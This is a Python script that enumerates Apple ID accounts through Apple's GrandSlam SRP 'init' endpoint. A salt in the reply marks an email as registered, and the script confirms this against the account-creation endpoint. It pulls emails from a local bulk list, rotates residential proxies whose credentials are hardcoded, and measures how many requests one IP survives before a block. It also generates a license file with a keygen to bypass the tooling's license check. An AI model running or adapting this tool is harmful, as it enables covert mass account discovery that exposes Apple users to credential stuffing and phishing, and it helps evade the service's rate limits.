#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
啃 GrandSlam(gsa.apple.com/grandslam/GsService2) SRP init 探针。
关键简化: init 只做密钥交换、账号存在性判定只依赖用户名 u(服务器不校验 A) → 发随机 A2k 即可,
  已注册号返 salt(s)/Status.ec=0, 未注册号 Status.ec≠0 报错。**不提交密码=无锁号风险。**
测: (1) 是否区分 已注册/未注册; (2) 单IP能连打几枪(复用度)。
anisette 用公共源。对照引擎 create 端点 GT。
"""
import os
import sys
import uuid
import time
import shutil
import plistlib

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

import requests as _rq
from curl_cffi import requests as rq

GS = "https://gsa.apple.com/grandslam/GsService2"
ANISETTE = "https://ani.sidestore.io/"


def get_ani():
    r = _rq.get(ANISETTE, headers={"User-Agent": "Provision/1.0"}, timeout=10, verify=False)
    j = r.json()
    assert j.get("X-Apple-I-MD") and j.get("X-Apple-I-MD-M"), "anisette 无效"
    return j


def sticky_proxy(tag):
    import check_appleid_create as eng
    base = eng.parse_proxy('us.urp.bestgo.work:12000:USER242214-zone-custom:a52630')
    return eng._apply_sticky_proxy(base, tag)


def build_body(ani, email):
    cpd = {
        "AppleIDClientIdentifier": ani["X-Mme-Device-Id"],
        "X-Apple-I-Client-Time": ani["X-Apple-I-Client-Time"],
        "X-Apple-I-MD": ani["X-Apple-I-MD"],
        "X-Apple-I-MD-LU": ani.get("X-Apple-I-MD-LU", ""),
        "X-Apple-I-MD-M": ani["X-Apple-I-MD-M"],
        "X-Apple-I-MD-RINFO": int(ani.get("X-Apple-I-MD-RINFO", 17106176)),
        "X-Apple-I-SRL-NO": ani.get("X-Apple-I-SRL-NO", "0"),
        "X-Apple-I-TimeZone": ani.get("X-Apple-I-TimeZone", "UTC"),
        "X-Apple-Locale": ani.get("X-Apple-Locale", "en_US"),
        "X-Mme-Device-Id": ani["X-Mme-Device-Id"],
        "bootstrap": True, "capp": "Setup", "ckgen": True, "dc": "#d4",
        "dec": True, "id": str(uuid.uuid4()).upper(), "pbe": False,
        "prkgen": True, "svct": "iCloud",
    }
    req = {"Header": {"Version": "1.0.1"},
           "Request": {"A2k": os.urandom(256), "cpd": cpd, "o": "init",
                       "ps": ["s2k", "s2k_fo"], "u": email}}
    return plistlib.dumps(req, fmt=plistlib.FMT_XML)


def gs_headers(ani):
    return {
        "Content-Type": "text/x-xml-plist",
        "Accept": "*/*",
        "User-Agent": "akd/1.0 CFNetwork/1240.0.4 Darwin/20.6.0",
        "X-MMe-Client-Info": ani.get("X-MMe-Client-Info",
            "<MacBookPro13,2> <macOS;13.1;22C65> <com.apple.AuthKit/1 (com.apple.dt.Xcode/3594.4.19)>"),
        "X-Apple-I-MD": ani["X-Apple-I-MD"],
        "X-Apple-I-MD-M": ani["X-Apple-I-MD-M"],
        "X-Apple-I-MD-RINFO": str(ani.get("X-Apple-I-MD-RINFO", "17106176")),
        "X-Mme-Device-Id": ani["X-Mme-Device-Id"],
        "X-Apple-I-Client-Time": ani["X-Apple-I-Client-Time"],
        "X-Apple-I-TimeZone": ani.get("X-Apple-I-TimeZone", "UTC"),
        "X-Apple-Locale": ani.get("X-Apple-Locale", "en_US"),
    }


def gs_init(sess, ani, email):
    try:
        r = sess.post(GS, headers=gs_headers(ani), data=build_body(ani, email),
                      timeout=20, impersonate="chrome", allow_redirects=False, verify=False)
        if r.status_code != 200:
            return f"HTTP{r.status_code}", "", False
        try:
            d = plistlib.loads(r.content)
            st = d.get("Response", {}).get("Status", {})
            ec = st.get("ec", "?")
            em = st.get("em", "")
            has_salt = "s" in d.get("Response", {})
            return f"ec={ec}", str(em)[:60], has_salt
        except Exception as e:
            return f"PARSE_ERR", (r.text or "")[:80], False
    except Exception as e:
        return f"EXC:{type(e).__name__}", "", False


def emails(n):
    d = r'C:\Users\Administrator\Desktop\毛'
    cands = sorted([(e.path, e.stat().st_size) for e in os.scandir(d)
                    if e.is_file() and e.name.lower().endswith('.txt')], key=lambda x: -x[1])
    out = []
    with open(cands[0][0], encoding='utf-8', errors='ignore') as f:
        for line in f:
            s = line.strip().split(':')[0].strip()
            if '@' in s:
                out.append(s)
            if len(out) >= n:
                break
    return out


def ground_truth(ems):
    gt = {}
    lic = os.path.join(HERE, 'license.key'); bak = lic + '.bak_gs'
    try:
        import license_guard, keygen
        mc = license_guard.machine_code()
        if os.path.exists(lic):
            shutil.copy2(lic, bak)
        with open(lic, 'w', encoding='utf-8') as f:
            f.write(keygen.make_license(mc))
        import check_appleid_create as eng
        eng._ensure_secrets(HERE)
        proxy = eng.parse_proxy('us.urp.bestgo.work:12000:USER242214-zone-custom:a52630')
        CREATE = 'https://account.apple.com/account/create/validation/appleid'
        for em in ems:
            try:
                ap = eng.AppleIDSession(proxy, max_uses=100000)
                ok, _ = eng.init_session(ap)
                if not ok:
                    gt[em] = '?'; ap.reset(); continue
                hh = {**eng.build_browser_headers(), 'Accept': 'application/json',
                      'Content-Type': 'application/json', 'Origin': 'https://account.apple.com',
                      'Referer': 'https://account.apple.com/account'}
                if ap.session_id: hh['X-Apple-ID-Session-Id'] = ap.session_id
                if ap.scnt: hh['scnt'] = ap.scnt
                if ap.hc_solution: hh['X-Apple-HC'] = ap.hc_solution
                pl = {"account": {"name": em, "person": {"name": {"firstName": "Test",
                      "lastName": "User"}, "birthday": "1990-01-15"}}}
                r = ap.session.post(CREATE, headers=hh, json=pl, proxies=ap.proxies(),
                                    timeout=15, allow_redirects=False)
                gt[em] = 'REG' if 'alreadyused' in (r.text or '').lower() else (
                    'UNREG' if r.status_code == 400 else f'{r.status_code}')
                ap.reset()
            except Exception:
                gt[em] = '?'
    finally:
        try:
            if os.path.exists(bak):
                shutil.copy2(bak, lic); os.remove(bak)
        except Exception:
            pass
    return gt


def main():
    print("啃 GrandSlam GsService2 SRP init(无密码=无锁号风险)")
    print("=" * 90)
    ani = get_ani()
    print(f"anisette OK MD={ani['X-Apple-I-MD'][:14]}..")

    ems = emails(36)
    print(f"取 GT(引擎 create) 扫 {len(ems)} 号找已注册/未注册对照 ...")
    gt = ground_truth(ems)
    regs = [e for e in ems if gt.get(e) == 'REG'][:3]
    unregs = [e for e in ems if gt.get(e) == 'UNREG'][:3]
    print(f"  GT汇总: REG={sum(1 for v in gt.values() if v=='REG')} UNREG={sum(1 for v in gt.values() if v=='UNREG')} 其它={sum(1 for v in gt.values() if v not in ('REG','UNREG'))}")
    print(f"  REG样本={regs}\n  UNREG样本={unregs}")
    sample = (regs + unregs) or ems[:4]

    print("\n[信号] 各号用全新IP打 GrandSlam init:")
    for em in sample:
        tag = "gs" + uuid.uuid4().hex[:6]
        pxy = sticky_proxy(tag)
        s = rq.Session(); s.proxies = {"http": pxy, "https": pxy}
        code, msg, salt = gs_init(s, ani, em)
        print(f"  {em:28} GT={gt.get(em,'?'):5} [{code}] salt={'有' if salt else '无'} {msg}")
        s.close()

    print("\n[复用] 单个IP连打 GrandSlam init 8 枪:")
    tag = "gr" + uuid.uuid4().hex[:6]
    pxy = sticky_proxy(tag)
    s = rq.Session(); s.proxies = {"http": pxy, "https": pxy}
    okn = 0; blk = False
    for i, em in enumerate((sample * 3)[:8]):
        code, msg, salt = gs_init(s, ani, em)
        print(f"  枪{i+1} {em:24} [{code}] salt={'有' if salt else '无'}")
        if code.startswith("ec=") and not blk:
            okn += 1
        if code in ("HTTP503", "HTTP429"):
            blk = True
        time.sleep(0.2)
    print(f"    → 阻断前正常应答 {okn} 枪")
    s.close()


if __name__ == "__main__":
    main()
